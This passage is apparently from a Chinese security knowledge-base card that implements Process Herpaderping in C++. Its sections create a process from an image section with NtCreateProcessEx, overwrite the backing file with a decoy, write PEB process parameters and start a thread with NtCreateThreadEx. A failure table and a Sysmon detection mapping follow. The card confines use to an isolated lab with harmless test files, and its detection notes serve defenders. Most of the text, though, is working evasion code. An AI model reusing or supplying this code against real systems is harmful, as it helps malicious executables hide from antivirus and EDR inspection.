        disk_bytes.size() != decoy_bytes.size() || fnv1a(disk_bytes) != decoy_sum)
        return fail(3, "decoy.verified", "on-disk decoy verification failed: " + win_err(e), "E_VERIFY");
// 关闭回读句柄。
    hCheck.reset();
    emit_log("INFO", "decoy.verified", 0, "on-disk bytes match decoy: fnv1a=" + hex64(decoy_sum), "", static_cast<long long>(disk_bytes.size()));
}
```
条件：见卡头前提；payload/decoy 为自备无害文件且不在系统目录，临时副本 .herp.tmp 不可已存在；Section 句柄与 cleanup 守卫由上层持有，本段不独自删除文件。
检测/噪声：本段产生针对 .herp.tmp 的 Sysmon 11（创建与截断覆写）及可能的 2（FileCreateTime）；权限/覆写/回读失败分别在 pe.written、section.created、decoy.overwritten、decoy.verified 留下 ERROR 日志，不产生进程创建事件。


### 13. 辅助函数 herp_create_and_start：建进程、基址核对、参数块与起线程

本段抽出 herp_create_and_start：由 Section 调用 NtCreateProcessEx 创建进程 → 读 PEB.ImageBaseAddress 核对首选基址 → 写入最小 RTL_USER_PROCESS_PARAMETERS 与 PEB.ProcessParameters → NtCreateThreadEx 从入口启动首线程。句柄与参数页守卫仍由调用方持有以维持原有析构顺序；失败返回 2/3/4。

```cpp
// ProcessHerpaderping.cpp 第 13/16 段：辅助函数 herp_create_and_start：建进程、基址核对、参数块与起线程
// herp_create_and_start：由 Section 创建进程、读 PEB.ImageBaseAddress 核对基址、写入最小进程参数块，
// 并用 NtCreateThreadEx 从映像入口启动首线程。
// 输入：fail 为失败记录函数；api/pp/target 来自 herp_stage；hProcess/hThread/params_guard为由调用方持有的守卫。
// 返回值：0 表示线程已创建；失败返回 2（NTSTATUS 非权限类/参数块过长）、3（基址不符）、4（NTSTATUS 权限类）。
// 失败分支：全部经 fail 写 ERROR 日志；调用方守卫在返回后关闭句柄、释放远端参数页并删除临时文件。
static int herp_create_and_start(int (*fail)(int, const char*, const std::string&, const char*), const NtApi& api, const PeInfo& pp,
                                  const std::wstring& target, HandleCloser& hProcess,
                                  HandleCloser& hThread, ParamsGuard& params_guard) {
// 步骤 5：由 Section 创建进程（9 参数）。Flags=0、InheritObjectTable=FALSE，
// ParentProcess=GetCurrentProcess()（伪句柄 -1），SectionHandle=hSection；不走 Win32 CreateProcessW。
// 准备接收进程句柄。
    HANDLE rawProc = nullptr;
    st = api.create_process_ex(&rawProc, PROCESS_ALL_ACCESS, nullptr, GetCurrentProcess(),
                               0, hSection.get(), nullptr, nullptr, FALSE);
// 建进程失败按 NTSTATUS 归类，权限 4、其余 2。
    if (st != kOk) { int rc = nt_rc(st); return fail(rc, "process.created", "NtCreateProcessEx(Section) failed: " +
        nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
// 把进程句柄交给 RAII 守卫，后续失败自动关闭。
    hProcess.reset(rawProc);
    emit_log("INFO", "process.created", 0, "NtCreateProcessEx(Section) ok: ntstatus=0x0");
// 步骤 6：读取子进程 PEB，确认内核从 Section 映射的基址与 PE 首选 ImageBase 一致。
    MyPbi pbi{}; ULONG pbi_ret = 0;
    st = api.query(hProcess.get(), kProcessBasicInformation, &pbi, sizeof(pbi), &pbi_ret);
    if (st != kOk || pbi_ret != sizeof(pbi) || !pbi.PebBaseAddress) {
// 查询失败按 NTSTATUS 归类，记录 peb.read 失败并返回。
        int rc = nt_rc(st); return fail(rc, "peb.read", "NtQueryInformationProcess failed: " + nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
    PVOID remote_base = nullptr; SIZE_T got = 0;
// 读取地址 = PebBaseAddress + 0x10（x64 PEB 的 ImageBaseAddress 偏移）。
    PVOID ib_field = static_cast<BYTE*>(pbi.PebBaseAddress) + kPebImageBaseOffsetX64;
    st = api.read(hProcess.get(), ib_field, &remote_base, sizeof(remote_base), &got);
    if (st != kOk || got != sizeof(remote_base) || !remote_base) {
// 读取失败按 NTSTATUS 归类，记录 peb.read 失败并返回。
        int rc = nt_rc(st); return fail(rc, "peb.read", "NtReadVirtualMemory(PEB+0x10) failed: " + nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
    const uint64_t image_base = reinterpret_cast<uint64_t>(remote_base);
// 不做跨基址重定位，基址不符直接拒绝。
    if (image_base != pp.image_base) // 不做跨基址重定位，基址不符直接拒绝
        return fail(3, "peb.read", "section mapped at unexpected base: " + hex64(image_base) +
                    " expected=" + hex64(pp.image_base) + " (no relocation applied)", "E_VERIFY");
    emit_log("INFO", "peb.read", 0, "PEB ImageBaseAddress matches preferred base: base=" + hex64(image_base));
// 步骤 7：构造最小 RTL_USER_PROCESS_PARAMETERS；字符串紧接 0x390 字节结构放在同一远程块，
// 避免多次远程分配产生悬空指针。Environment 留空，要求测试 PE 不依赖环境变量。
// 命令行仅含带引号的临时文件路径。
    std::wstring cmd = L"\"" + target + L"\"";
    size_t slash = target.find_last_of(L"\\/");
    std::wstring dir = (slash == std::wstring::npos) ? L"." : target.substr(0, slash);
    auto wbytes = [](const std::wstring& s) { return (s.size() + 1) * sizeof(wchar_t); };
// 总长度 = 参数结构 + 三条字符串，作为远程分配与写入长度。
    const size_t total = kParamsSize + wbytes(target) + wbytes(cmd) + wbytes(dir);
    struct alignas(8) ParamBlock { uint8_t b[kParamsSize + 4096]; }; // 260 字符路径下足够
// 零初始化本地参数块。
    ParamBlock local{};
    if (total > sizeof(local.b)) return fail(1, "params.ready", "E_ARG: constructed parameters exceed local buffer", "E_ARG");
// 把本地缓冲前 0x88 字节解释为进程参数结构。
    MyProcParams* pp_ptr = reinterpret_cast<MyProcParams*>(local.b);
// MaximumLength/Length 都设为 kParamsSize，表示整块参数长度。
    pp_ptr->MaximumLength = static_cast<ULONG>(kParamsSize); pp_ptr->Length = static_cast<ULONG>(kParamsSize);
    pp_ptr->Flags = 0x00000001; // RTL_USER_PROC_PARAMS_NORMALIZED
    pp_ptr->Environment = nullptr;
    size_t off = kParamsSize;
    auto put_str = [&](UNICODE_STRING& us, const std::wstring& s) {
// 按字节数拷贝字符串（含 NUL）。
        std::memcpy(local.b + off, s.c_str(), wbytes(s));
        us.Length = static_cast<USHORT>(s.size() * sizeof(wchar_t));
        us.MaximumLength = static_cast<USHORT>(wbytes(s));
        us.Buffer = reinterpret_cast<PWSTR>(off); // 先填块内偏移，远程分配后加基址
        off += wbytes(s);
    };
// 依次写入 CurrentDirectoryPath、ImagePathName 与 CommandLine。
    put_str(pp_ptr->CurrentDirectoryPath, dir); put_str(pp_ptr->ImagePathName, target); put_str(pp_ptr->CommandLine, cmd);
    UNICODE_STRING* strs[] = {&pp_ptr->CurrentDirectoryPath, &pp_ptr->ImagePathName, &pp_ptr->CommandLine};
// 准备远程参数块基址与分配长度。
    PVOID remote_params = nullptr; SIZE_T region = total;
    st = api.alloc(hProcess.get(), &remote_params, 0, &region, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
// 分配失败按 NTSTATUS 归类，记录 params.ready 失败并返回。
    if (st != kOk || !remote_params) {
        int rc = nt_rc(st); return fail(rc, "params.ready", "NtAllocateVirtualMemory(params) failed: " + nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
// 登记 ParamsGuard，之后失败自动以 MEM_RELEASE 释放远端参数页。
    params_guard.proc = hProcess.get();
// 填入进程句柄、远程基址与释放函数指针。
    params_guard.ptr = remote_params; params_guard.free_fn = api.free;
    for (UNICODE_STRING* us : strs) // 块内偏移 → 子进程绝对地址
// 绝对地址 = 远程参数块基址 + 块内偏移。
        us->Buffer = reinterpret_cast<PWSTR>(reinterpret_cast<uintptr_t>(remote_params) + reinterpret_cast<uintptr_t>(us->Buffer));
    SIZE_T written = 0;
// NtWriteVirtualMemory 把整块参数写入子进程。
    st = api.write(hProcess.get(), remote_params, local.b, total, &written);
    if (st != kOk || written != total) {
// 写入失败按 NTSTATUS 归类，并记录实写字节数。
        int rc = nt_rc(st); return fail(rc == 4 ? 4 : 2, "params.ready", "NtWriteVirtualMemory(params) failed: " +
            nt_err(st) + " written=" + std::to_string(written), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
// PEB+0x20 = ProcessParameters，CRT 启动需要该字段指向有效参数块。
    PVOID params_field = static_cast<BYTE*>(pbi.PebBaseAddress) + kPebProcessParamsOffsetX64;
// 把远程参数块地址写入子进程 PEB。
    st = api.write(hProcess.get(), params_field, &remote_params, sizeof(remote_params), &written);
    if (st != kOk || written != sizeof(remote_params)) {
// 写入失败按 NTSTATUS 归类并返回。
        int rc = nt_rc(st); return fail(rc == 4 ? 4 : 2, "params.ready", "NtWriteVirtualMemory(PEB.ProcessParameters) failed: " +
            nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
// 记录远端参数块就绪与字节数。
    emit_log("INFO", "params.ready", 0, "remote process parameters written: bytes=" + std::to_string(total), "", static_cast<long long>(total));
// 步骤 8：NtCreateThreadEx 启动首线程。内核以 ntdll!RtlUserThreadStart 为起始 Rip，
// 并把 StartRoutine(ImageBase+入口RVA) 与 Argument(参数块地址) 作为入口调用参数传入。
    // CreateSuspended=FALSE；栈保留/提交大小传 0 表示采用 PE 可选头默认值；Win8+ 允许 lpBytesBuffer=nullptr。
// 准备接收线程句柄。
    HANDLE rawThread = nullptr;
// 入口地址 = 映像基址 + AddressOfEntryPoint。
    PVOID entry = reinterpret_cast<PVOID>(image_base + pp.entry_rva);
    st = api.create_thread_ex(&rawThread, THREAD_ALL_ACCESS, nullptr, hProcess.get(), entry, remote_params, FALSE, 0, 0, 0, nullptr);
// 建线程失败按 NTSTATUS 归类，权限 4、其余 2。
    if (st != kOk) { int rc = nt_rc(st); return fail(rc, "thread.created", "NtCreateThreadEx failed: " + nt_err(st), rc == 4 ? "E_PERM" : "E_INTERNAL"); }
// 把线程句柄交给 RAII 守卫，后续失败自动关闭。
    hThread.reset(rawThread);
// 记录入口地址与非挂起标记。
    emit_log("INFO", "thread.created", 0, "NtCreateThreadEx ok: entry=" + hex64(image_base + pp.entry_rva) + " suspended=0");
}
```
条件：见卡头前提；仅对隔离靶场中由本卡经 NtCreateProcessEx(Section) 创建的测试子进程操作；Section 映射基址须等于 PE 首选 ImageBase（本卡不做跨基址重定位）。
检测/噪声：NtCreateProcessEx(Section)+NtCreateThreadEx 产生进程与线程活动（Sysmon 1/4688 常缺失，25 视版本与配置而定）；基址不符在 peb.read 记 ERROR 并退出 3，不写参数、不起线程。


### 14. 辅助函数 herp_wait_and_cleanup：等待退出、读退出码与超时终止

本段抽出 herp_wait_and_cleanup：按 wait_ms 等待子进程、读退出码，成功路径删除 .herp.tmp 并记 cleanup.target_deleted，超时/失败路径只终止本卡创建的测试子进程并记 terminate.ok。该段只使用调用方持有的进程句柄与临时路径，返回 0 或 2。

```cpp
// ProcessHerpaderping.cpp 第 14/16 段：辅助函数 herp_wait_and_cleanup：等待退出、读退出码与超时终止
// herp_wait_and_cleanup：按 o.wait_ms 等待子进程、读退出码，成功路径删除被诱饵覆写的临时文件，
// 超时或失败路径只终止本卡创建的测试子进程。
// 输入：o 提供 wait_ms；hProcess 为调用方持有的子进程句柄；target 为临时文件路径；e 回填 Win32 错误；fail 记录失败事件。
// 输出：无额外输出，成功时清空 cleanup.path（由调用方守卫持有）。
// 返回值：0 表示子进程退出码为 0；失败返回 2（超时、等待/读取失败、子进程非 0 退出）。
static int herp_wait_and_cleanup(const Options& o, HANDLE hProcess,
                                 const std::wstring& target, DWORD& e,
                                 int (*fail)(int, const char*, const std::string&, const char*)) {
// 步骤 9：等待子进程退出、读退出码；超时或失败时只终止本卡创建的测试子进程。
// 按配置的 wait_ms 等待进程句柄。
    DWORD wr = WaitForSingleObject(hProcess, o.wait_ms);
// WAIT_OBJECT_0 表示子进程已终止。
    if (wr == WAIT_OBJECT_0) {
// 准备接收退出码。
        DWORD code = 0;
// 读取失败按 E_INTERNAL(2) 返回。
        if (!GetExitCodeProcess(hProcess, &code)) return fail(2, "process.exited", "GetExitCodeProcess failed: " + win_err(GetLastError()), "E_INTERNAL");
// 退出码非 0 时记 ERROR 日志并返回 2。
        if (code != 0) {
// 记录退出码与 E_INTERNAL 原因。
            emit_log("ERROR", "process.exited", 2, "child exited: exit_code=" + std::to_string(code),
                     err_code("E_INTERNAL", "payload exit_code != 0"));
// 退出码非 0 按失败返回。
            return 2;
        }
// 子进程与句柄关闭后再删除被诱饵覆写的临时文件；失败则保留 TargetCleanup 兜底。
// 删除失败记 cleanup.warn WARN，不阻断退出。
        if (!DeleteFileW(target.c_str()))
// 删除成功后清空 cleanup.path 避免重复删除，并记录 cleanup.target_deleted。
            emit_log("WARN", "cleanup.warn", 0, "transient target delete failed: " + win_err(GetLastError()));
        else { cleanup.path.clear(); emit_log("INFO", "cleanup.target_deleted", 0, "transient target deleted"); }
// 记录 process.exited 成功事件。
        emit_log("INFO", "process.exited", 0, "child exited: exit_code=0");
// 子进程正常退出且临时文件已处理，返回 0。
        return 0;
    }
// 等待超时或失败：保存 Win32 错误码用于日志。
    e = GetLastError();
// 终止本卡挂起创建的测试子进程，避免残留受篡改进程。
    TerminateProcess(hProcess, 1);
// 最多等待 5 秒回收。
    WaitForSingleObject(hProcess, 5000);
// 按超时与否选择 E_TIMEOUT/E_INTERNAL 短码，返回 2；清理守卫随后删除临时文件并关闭句柄。
    return fail(2, "terminate.ok", "child did not exit within wait_ms; terminated own test child: " +
                win_err(e), wr == WAIT_TIMEOUT ? "E_TIMEOUT" : "E_INTERNAL");
}
```
条件：见卡头前提；仅终止本卡创建的测试子进程，不触碰系统进程；成功路径由上层 cleanup 守卫完成临时文件删除。
检测/噪声：成功路径删除 .herp.tmp 并记 cleanup.target_deleted/process.exited；超时在 terminate.ok 记 ERROR 并终止自建子进程；删除失败记 cleanup.warn WARN，详见「对应检测观测」。


### 15. 主流程 run_herpaderp：守卫声明与三段编排

本段保留 run_herpaderp 作为薄编排层：在一处声明 fail lambda 与全部 RAII 守卫，按原顺序依次调用三个辅助函数并在首个非 0 返回处退出。集中声明使 hThread → params_guard → hProcess → hCheck → hOver → hSection → hFile → cleanup 的析构次序与拆分前完全一致，退出码与日志事件原样透传。

```cpp
// ProcessHerpaderping.cpp 第 15/16 段：主流程 run_herpaderp：守卫声明与三段编排
// run_herpaderp：Process Herpaderping 主流程入口，按阶段把工作交给三个静态辅助函数。
// 本函数不再包含具体系统调用，只负责持有跨阶段状态、按序编排并原样透传返回码。
// 三个辅助函数均为 static 且位于同一匿名命名空间，调用时 fail lambda 隐式转换为函数指针。
// 任一阶段失败都立即返回，后续阶段不执行；已创建的句柄与参数页由守卫按顺序释放。
// 本段只做编排，具体 API 调用顺序、日志事件与退出码全部保留在三个辅助函数内。
// 输入：合并后的 Options（仅用 wait_ms）与 payload/decoy 的 UTF-16 路径 pw/dw。
// 输出：无直接输出，全部结果经日志与子进程状态体现；所有 RAII 守卫在本函数作用域内按原顺序析构。
// 返回值：0 成功；1/3 参数、文件与校验失败；4 权限类失败；2 其余运行期失败（含超时、子进程非 0 退出）。
// 失败分支：任一辅助函数非 0 立即原样返回，守卫负责关闭句柄、释放远端参数页并删除临时文件。
int run_herpaderp(const Options& o, const std::wstring& pw, const std::wstring& dw) {
    auto fail = [](int rc, const char* ev, const std::string& msg, const char* code) -> int {
        emit_log("ERROR", ev, rc, msg, err_code(code, msg)); return rc;
    };
    // fail lambda：统一失败出口；写 ERROR 日志并返回 rc，无捕获，可传给辅助函数。
    // 下列声明集中在本作用域，保证守卫析构顺序与拆函数前一致：hThread → params_guard → hProcess → hCheck → hOver → hSection → hFile → cleanup。
    // 输入缓冲、Win32 错误码、错误文本与 PE 元数据在此声明，herp_stage 回填 pp 供后续基址/入口比对。
    std::vector<uint8_t> payload_bytes, decoy_bytes; DWORD e = 0; std::string err; PeInfo pp;
    // 临时路径由 herp_stage 派生并回填，供 aux 阶段构造进程参数与最终清理共用。
    std::wstring target;
    // cleanup 必须最早声明、最晚析构：所有句柄关闭后才删除 .herp.tmp。
    TargetCleanup cleanup;
    // 九个 ntdll 导出由 herp_stage 解析后填入，后续两阶段直接复用同一份函数指针。
    NtApi api;
    // 五个句柄守卫按原始声明顺序集中构造，reset 时接管辅助函数解析出的原始句柄。
    HandleCloser hFile, hSection, hOver, hCheck, hProcess;
    // 远端参数页守卫跨 herp_create_and_start 存活，失败与等待结束后都由它释放。
    ParamsGuard params_guard;
    // 线程句柄最后声明，保证析构时最先关闭，与拆分前一致。
    HandleCloser hThread;
    // 阶段一：校验、建节、覆写诱饵；失败时立即返回，已建句柄由守卫释放。
    // 返回码原样透传：1 参数/文件，2 API/写失败，3 校验失败，4 权限/共享冲突。
    int rc = herp_stage(pw, dw, fail, pp, target, cleanup, api, hFile, hSection, hOver, hCheck, e);
    if (rc) return rc;
    // 阶段二：由 Section 建进程、核对基址、写参数并起线程；失败时由守卫终止/释放。
    // 仅在阶段一成功后执行，保证 hSection 有效且磁盘内容已是诱饵。
    rc = herp_create_and_start(fail, api, pp, target, hProcess, hThread, params_guard);
    if (rc) return rc;
    // 阶段三：等待退出、按退出码清理；成功返回 0，超时返回 2。
    // 进程句柄仍由本作用域守卫持有，等待结束后才按原顺序关闭。
    return herp_wait_and_cleanup(o, hProcess.get(), target, e, fail);
}
```
条件：见卡头前提；仅在已授权隔离靶场运行，正式运行须显式提供 payload/decoy；守卫的集中声明是本段正确性的前提。
检测/噪声：本段自身不产生系统事件，仅通过三个辅助函数间接触发；工具进程启动的 Sysmon 1/4688 与 stderr JSON Lines 事件序列与拆分前一致。

### 16. 程序入口、帮助与异常兜底

main 调用 merge_config 合并并校验配置，处理 --help 打印用法后退出 0，把 UTF-8 路径转成 UTF-16、输出 config.loaded，再按 --selftest 分派到离线自检或 run_herpaderp。配置失败按返回码 1/3 退出，异常兜底写 fatal 并退出 2（E_INTERNAL）；--help 与成功路径退出 0。

```cpp
// ProcessHerpaderping.cpp 第 16/16 段：程序入口、帮助与异常兜底
} // namespace
// main：程序入口。调用 merge_config 合并四层配置并校验，处理 --help，把 UTF-8 路径转为 UTF-16 后输出 config.loaded，
// 再按 --selftest 分派到离线自检或主流程。返回 --help 为 0；配置失败为 1 或 3；自检/主流程的 0–4 原样透传；
// 未捕获异常兜底为 2（E_INTERNAL）。失败分支都会向 stderr 写一条 fatal 日志；本函数不直接操作任何进程。
int main(int argc, char** argv) {
// 选项与错误文本缓冲。
    Options o; std::string err;
// 第一步：合并配置；返回值 0 可能是成功，也可能是仅请求 --help。
    int ec = merge_config(argc, argv, o, err);
// 合并失败：写 fatal 日志并返回 1 或 3；err 为空时用占位说明，避免输出空消息。
    if (ec) { emit_log("ERROR", "fatal", ec, err.empty() ? std::string("config failed") : err,
// err 字段写同一文本（为空时 emit_log 不输出 err）。
                       err.empty() ? std::string("") : err); return ec; }
// --help：打印用法后退出 0，不校验 payload/decoy，也不创建进程。
    if (o.help) {
// 用法文本列出选项范围、四层优先级与安全边界。
        std::printf("Usage: ProcessHerpaderping [--payload PATH] [--decoy PATH] [--config PATH] "
                    "[--log-level DEBUG|INFO|WARN|ERROR] [--wait-ms 100..600000] [--selftest] [--help]\n"
                    "Config priority: CLI > CSKF_* env > JSON > compile-time macro defaults.\n"
                    "Only self-provided harmless AMD64 PE32+ test files and non-PE decoys in a lab directory.\n");
// 帮助路径成功退出。
        return 0;
    }
// 第二步：把已校验的 UTF-8 路径转成 UTF-16 供宽字符 API 使用；配置阶段已校验，此处仍兜底。
    std::wstring pw, dw;
// 任一转换失败（配置阶段已查过 UTF-8，此处为兜底）按 E_ARG 退出 1。
    if (!utf8_to_wide(o.payload, pw) || !utf8_to_wide(o.decoy, dw)) {
        emit_log("ERROR", "fatal", 1, "invalid UTF-8 path", err_code("E_ARG", "utf8_to_wide")); return 1; }
// 第三步：记录合并后的配置摘要（路径、等待毫秒、日志级别与 selftest 标记），不含配置原文与凭据。
    emit_log("INFO", "config.loaded", 0, "config loaded: payload=" + o.payload +
             " decoy=" + o.decoy + " wait_ms=" + std::to_string(o.wait_ms) +
             " log_level=" + o.log + (o.selftest ? " selftest=1" : " selftest=0"));
// 异常兜底：选择离线自检或主注入流程，正常失败已在内部处理。
    try { return o.selftest ? run_selftest(o, pw, dw) : run_herpaderp(o, pw, dw); }
// 捕获标准异常并写 fatal（E_INTERNAL），退出 2。
    catch (const std::exception& ex) {
        emit_log("ERROR", "fatal", 2, std::string("unexpected exception: ") + ex.what(), err_code("E_INTERNAL", "exception")); return 2;
// 捕获任意非标准异常，不输出未知异常内容，同样按 E_INTERNAL 退出 2。
    } catch (...) {
        emit_log("ERROR", "fatal", 2, "unexpected non-standard exception", err_code("E_INTERNAL", "exception")); return 2;
    }
}
```
条件：见卡头前提；本段另需控制台或 stderr 可写以输出帮助与日志；正式运行须由命令行、环境变量或 JSON 显式提供 <PAYLOAD_PE> 与 <DECOY_FILE>。
检测/噪声：工具进程启动会产生 Sysmon 1/4688，命令行含 --payload/--decoy/--wait-ms 等参数；stderr JSON Lines 事件可与文件事件按时间与路径对齐，--help 与参数错误分支不创建子进程。


## 预期行为与失败分支

正常链路：`merge_config` 合并四层配置并校验（`config.loaded`）→ 读取并校验 `<PAYLOAD_PE>` 的 DOS/NT 头、PE32+/AMD64、节表、入口与无导入约束（`pe.payload`），校验 `<DECOY_FILE>` 非 PE 且大小合法（`decoy.checked`）→ 解析九个 ntdll 导出（`api.resolved`）→ `CreateFileW(CREATE_NEW)` 创建 `.herp.tmp`、写 PE 并 `FlushFileBuffers`（`pe.written`）→ `NtCreateSection(SEC_IMAGE)` + `NtQuerySection(SectionImageInformation)` 核对入口 RVA（`section.created`）→ 关闭首次文件句柄（`file.closed`）→ 以 `FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE` 重开、`TRUNCATE_EXISTING` 并写入诱饵（`decoy.overwritten`）→ 回读比对长度与 FNV-1a（`decoy.verified`）→ `NtCreateProcessEx(Section)`（`process.created`）→ 读 `PEB.ImageBaseAddress` 并与首选基址核对（`peb.read`）→ 写入远端进程参数块与 `PEB.ProcessParameters`（`params.ready`）→ `NtCreateThreadEx`（`thread.created`）→ `WaitForSingleObject` + `GetExitCodeProcess`（`process.exited`）→ 删除 `.herp.tmp`（`cleanup.target_deleted`）并关闭全部句柄，退出 0。自备测试 PE 返回非 0 时记 `process.exited` 并退出 2。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 命令行未知参数、缺值、`--wait-ms` 非整数或越界 | 合并阶段拒绝，不创建文件 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 合并阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、重复键、顶层非对象、非 UTF-8、超 1 MiB 或尾随内容 | 读配置阶段拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON 字段类型不符（应为字符串却给数字等） | 合并阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 未显式提供 `<PAYLOAD_PE>` 或 `<DECOY_FILE>`，仅靠编译期占位符默认值 | 校验阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| 路径超 260 字符、非法 UTF-8、两路径相同，或位于系统目录/Program Files | 护栏拒绝，不读取文件 | 1 | `E_ARG`（`fatal`） |
| 文件不存在、不可读或超过 64 MiB | 读文件阶段拒绝 | 1 | `E_NOT_FOUND`（`fatal`） |
| `<PAYLOAD_PE>` DOS/NT 签名错、非 PE32+/AMD64、DLL、`SizeOfImage` 不合理、节表/入口越界或含导入/延迟导入/CLR | PE 校验拒绝，不创建文件 | 3 | `E_VERIFY`（`fatal`） |
| `<DECOY_FILE>` 为空、超 64 MiB 或以 `MZ` 开头 | 诱饵校验拒绝，不创建文件 | 3 | `E_VERIFY`（`fatal`） |
| 派生 `.herp.tmp` 已存在或路径超 260 字符 | 护栏拒绝，不覆盖既有文件 | 1 | `E_ARG`（`fatal`） |
| `CreateFileW(CREATE_NEW)` 或重开覆写返回 `ERROR_ACCESS_DENIED` / `ERROR_SHARING_VIOLATION` | 不继续；`TargetCleanup` 删除临时文件 | 4 | `E_PERM`（`pe.written`/`decoy.overwritten`） |
| 写 PE 或写诱饵短写、写失败或 `FlushFileBuffers` 失败 | 停止后续调用；`TargetCleanup` 删除临时文件 | 2 | `E_INTERNAL`（`pe.written`/`decoy.overwritten`） |
| 重开覆写返回 `ERROR_USER_MAPPED_FILE`（1224） | NTFS 拒绝覆写活动映像页区间；不静默重试，删除临时文件退出并提示检查时序 | 2 | `E_INTERNAL`（`decoy.overwritten`） |
| `NtCreateSection(SEC_IMAGE)` 返回 `STATUS_INVALID_IMAGE_FORMAT`（`0xC000007B`）或 `STATUS_ACCESS_DENIED`（`0xC0000022`） | 不关闭/不重开；`TargetCleanup` 删除临时文件 | 2 或 4 | `E_INTERNAL`/`E_PERM`（`section.created`） |
| `NtQuerySection(SectionImageInformation)` 失败或 `TransferAddress` 与本地 `AddressOfEntryPoint` 不符 | 停止后续调用并清理临时文件 | 2 或 3 | `E_INTERNAL`/`E_VERIFY`（`section.created`） |
| 回读磁盘内容与 `<DECOY_FILE>` 长度或 FNV-1a 不符 | 不创建进程；清理临时文件 | 3 | `E_VERIFY`（`decoy.verified`） |
| `NtCreateProcessEx` 返回 `STATUS_ACCESS_DENIED`、`STATUS_INVALID_PARAMETER` 等 | 关闭 Section 与句柄并删除临时文件 | 2 或 4 | `E_INTERNAL`/`E_PERM`（`process.created`） |
| `PEB.ImageBaseAddress` 与首选 `ImageBase` 不符 | 不写参数、不起线程；由句柄关闭后系统回收子进程，删除临时文件 | 3 | `E_VERIFY`（`peb.read`） |
| `NtAllocateVirtualMemory`/`NtWriteVirtualMemory`/`NtCreateThreadEx` 失败 | `ParamsGuard` 释放远端参数页；`TerminateProcess` 终止本卡创建的测试子进程并删除临时文件 | 2 或 4 | `E_INTERNAL`/`E_PERM`（`params.ready`/`thread.created`） |
| `WaitForSingleObject` 超时或失败 | `TerminateProcess` 终止测试子进程并等待回收，删除临时文件 | 2 | `E_TIMEOUT`（超时）/`E_INTERNAL`（`terminate.ok`） |
| 子进程正常退出但退出码非 0 | 记 `process.exited` 及退出码，删除临时文件后按失败返回 | 2 | `E_INTERNAL` |
| `--selftest` | 只校验配置、路径护栏、PE 头与诱饵内容并输出样例日志，不写文件、不调用 NT API | 0/1/3 | `selftest.begin`/`selftest.log`/`selftest.ok` |

## 对应检测观测

以下观测点按 Microsoft Learn、Sysinternals Sysmon 说明与库内检测资料整理；本卡只做静态撰写与核对，未编译、未运行注入代码，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命名以 `sysmon64 -s` 输出和部署配置为准，命中条件与阈值需在隔离靶场核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[机制与源码拆解](../../../内存与执行环境/进程注入家族/机制与源码拆解.md)、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。

- **Sysmon 事件 ID 11（FileCreate）**：`Microsoft-Windows-Sysmon/Operational`，字段含 `RuleName`、`UtcTime`、`ProcessGuid`、`ProcessId`、`Image`（本卡工具路径）、`TargetFilename`（`<PAYLOAD_PE>.herp.tmp`）、`CreationUtcTime`。本卡对同一路径先 `CREATE_NEW` 写入 PE，再以 `TRUNCATE_EXISTING` 覆写为 `<DECOY_FILE>`，两次创建/截断均可触发 11；在进程创建前后极短时间内对同一路径的写/覆盖，并与异常进程映像关联，是 herpaderping 的文件侧线索。库内 [11_file_create/include_executables.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/11_file_create/include_executables.xml) 给出可执行与可写目录采集片段；排除规则会成为盲区。
- **Sysmon 事件 ID 2（FileCreateTime）**：字段含 `RuleName`、`UtcTime`、`ProcessGuid`、`ProcessId`、`Image`、`TargetFilename`、`CreationUtcTime`、`PreviousCreationUtcTime`。`TRUNCATE_EXISTING` 改写文件创建时间时可出现 2，与事件 11 按 `TargetFilename` 关联可定位「同一路径先成 PE、后被覆写」；纯原地写且未改创建时间时不必然触发 2，实际触发条件写卡时回填。库内 [2_file_create_time/include_executables.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/2_file_create_time/include_executables.xml) 为对应配置片段。
- **Sysmon 事件 ID 1（ProcessCreate）、25（ProcessTampering）与安全日志 4688**：子进程经 `NtCreateProcessEx(Section)` 创建、不经 `CreateProcessW`，因此 Sysmon 1 与 4688 常缺失或父子关系与常规链不同（写卡时回填）；部分 Sysmon 版本与配置下，25 可报 `Type` 为 `Image is locked`/`File is locked` 一类的映像变更，字段含 `ProcessGuid`、`ProcessId`、`Image`、`Type`。库内 [25_process_tampering/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/25_process_tampering/include_all.xml) 采集全部 25 事件，[SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md) 记录事件编号与语义；Sysmon 7（ImageLoad）是否出现该映像路径写卡时回填。
